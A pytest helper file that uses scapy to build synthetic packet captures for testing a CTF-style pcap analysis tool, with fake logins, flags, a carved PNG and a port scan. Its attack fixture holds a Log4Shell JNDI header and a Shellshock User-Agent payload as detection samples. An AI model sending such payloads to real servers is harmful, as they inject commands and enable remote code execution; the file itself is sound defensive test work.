"""Shared helpers: every capture is built here with scapy, nothing is read from disk or the network."""
import csv
import base64
import shutil
import subprocess
import sys
from pathlib import Path

import pytest
from scapy.all import DNS, DNSQR, DNSRR, IP, TCP, UDP, Ether, Raw, wrpcap

ROOT = Path(__file__).resolve().parent.parent
SCRIPT = ROOT / "pcapxploit.py"
sys.path.insert(0, str(ROOT))

CLIENT, SERVER, RESOLVER = "203.0.113.9", "192.168.1.10", "192.168.1.1"
PNG = b"\x89PNG\r\n\x1a\n" + b"A" * 40 + b"IEND\xaeB`\x82"
NOTE = b"meeting notes: flag{in_body}\n"
SCAN_PORTS = list(range(7001, 7013))

needs_tshark = pytest.mark.skipif(shutil.which("tshark") is None, reason="tshark not installed")


class Stream:
    """One TCP connection with a handshake and correct sequence numbers."""

    def __init__(self, packets, sport, dport, client=CLIENT, server=SERVER):
        self.packets, self.sport, self.dport = packets, sport, dport
        self.c, self.s = client, server
        self.cseq, self.sseq = 1000, 5000
        self._add(self.c, self.s, sport, dport, "S", 999, 0)
        self._add(self.s, self.c, dport, sport, "SA", 4999, 1000)
        self._add(self.c, self.s, sport, dport, "A", 1000, 5000)

    def _add(self, src, dst, sport, dport, flags, seq, ack, data=b""):
        packet = Ether() / IP(src=src, dst=dst) / TCP(sport=sport, dport=dport, flags=flags, seq=seq, ack=ack)
        self.packets.append(packet / Raw(data) if data else packet)

    def client(self, data):
        self._add(self.c, self.s, self.sport, self.dport, "PA", self.cseq, self.sseq, data)
        self.cseq += len(data)

    def server(self, data):
        self._add(self.s, self.c, self.dport, self.sport, "PA", self.sseq, self.cseq, data)
        self.sseq += len(data)

    def post(self, body, status):
        self.client(b"POST /login HTTP/1.1\r\nHost: v\r\nContent-Length: %d\r\n\r\n" % len(body) + body)
        self.server(b"HTTP/1.1 " + status + b"\r\nContent-Length: 2\r\n\r\nok")

    def get(self, path, body=b"ok", headers=b""):
        self.client(b"GET " + path + b" HTTP/1.1\r\nHost: v\r\n" + headers + b"\r\n")
        self.server(b"HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: %d\r\n\r\n" % len(body) + body)


def dns_lookup(packets, client, name, address):
    query = DNS(id=7, rd=1, qd=DNSQR(qname=name))
    answer = DNS(id=7, qr=1, rd=1, ra=1, qd=DNSQR(qname=name), an=DNSRR(rrname=name, rdata=address))
    packets.append(Ether() / IP(src=client, dst=RESOLVER) / UDP(sport=53000, dport=53) / query)
    packets.append(Ether() / IP(src=RESOLVER, dst=client) / UDP(sport=53, dport=53000) / answer)


def rows(path):
    with open(path, encoding="utf-8", newline="") as f:
        return list(csv.DictReader(f))


def run_tool(pcap, out, *args, flag="flag"):
    """Run the CLI the way a user would; returns the CompletedProcess."""
    cmd = [sys.executable, str(SCRIPT), str(pcap)] + ([flag] if flag else []) + ["-o", str(out), *args]
    return subprocess.run(cmd, capture_output=True, text=True)


@pytest.fixture(scope="session")
def attack_pcap(tmp_path_factory):
    """A capture holding one example of everything the tool claims to find."""
    packets = []
    dns_lookup(packets, CLIENT, "files.example.test", "198.51.100.7")

    web = Stream(packets, 40001, 80)
    web.post(b"username=admin&password=wrong1", b"401 Unauthorized")
    web.post(b"username=admin&password=S3cret", b"200 OK")
    Stream(packets, 40002, 80).post(b'{"username":"bob","password":"jsonpw"}', b"200 OK")

    Stream(packets, 40003, 80).get(
        b"/?q=flag{in_uri}",
        headers=b"User-Agent: ${jndi:ldap://e/a}\r\nAuthorization: Basic " + base64.b64encode(b"root:toor") + b"\r\n")
    Stream(packets, 40004, 80).get(b"/cgi-bin/status", headers=b"User-Agent: () { :; }; echo pwned\r\n")
    Stream(packets, 40005, 80).get(b"/note.txt", body=NOTE)

    ftp = Stream(packets, 40010, 21)
    ftp.client(b"USER ftpuser\r\n")
    ftp.server(b"331 password\r\n")
    ftp.client(b"PASS ftppass\r\n")
    ftp.server(b"230 ok\r\n")
    ftp = Stream(packets, 40011, 21)
    ftp.client(b"USER guest\r\n")
    ftp.server(b"331 password\r\n")
    ftp.client(b"PASS nope\r\n")
    ftp.server(b"530 denied\r\n")

    smtp = Stream(packets, 40020, 25)
    smtp.server(b"220 mail ESMTP\r\n")
    smtp.client(b"AUTH PLAIN " + base64.b64encode(b"\0u@example.com\0mailpass") + b"\r\n")
    smtp.server(b"235 ok\r\n")

    raw = Stream(packets, 40030, 9009)
    raw.client(b"\x00hello flag{in_payload} bye\x00")
    raw.client(b"junk" + PNG[:20])      # the PNG spans two TCP segments
    raw.client(PNG[20:] + b"junk")

    for i, port in enumerate(SCAN_PORTS):   # SYN probes answered with RST
        packets.append(Ether() / IP(src=CLIENT, dst=SERVER) / TCP(sport=41000 + i, dport=port, flags="S", seq=1))
        packets.append(Ether() / IP(src=SERVER, dst=CLIENT) / TCP(sport=port, dport=41000 + i, flags="RA", seq=0, ack=2))

    path = tmp_path_factory.mktemp("attack") / "attack.pcap"
    wrpcap(str(path), packets)
    return path


@pytest.fixture(scope="session")
def benign_pcap(tmp_path_factory):
    """Ordinary browsing: a DNS lookup and twelve plain HTTP downloads, nothing to find."""
    packets = []
    client, server = "192.168.1.50", "198.51.100.7"
    dns_lookup(packets, client, "www.example.test", server)
    for i in range(12):
        Stream(packets, 50000 + i, 80, client, server).get(b"/page%d.html" % i, body=b"<p>hello</p>")
    path = tmp_path_factory.mktemp("benign") / "benign.pcap"
    wrpcap(str(path), packets)
    return path


@pytest.fixture(scope="session")
def attack_report(attack_pcap, tmp_path_factory):
    out = tmp_path_factory.mktemp("attack_out")
    result = run_tool(attack_pcap, out, "--carve-files")
    assert result.returncode == 0, result.stderr
    return out


@pytest.fixture(scope="session")
def benign_report(benign_pcap, tmp_path_factory):
    out = tmp_path_factory.mktemp("benign_out")
    result = run_tool(benign_pcap, out, "--carve-files")
    assert result.returncode == 0, result.stderr
    return out
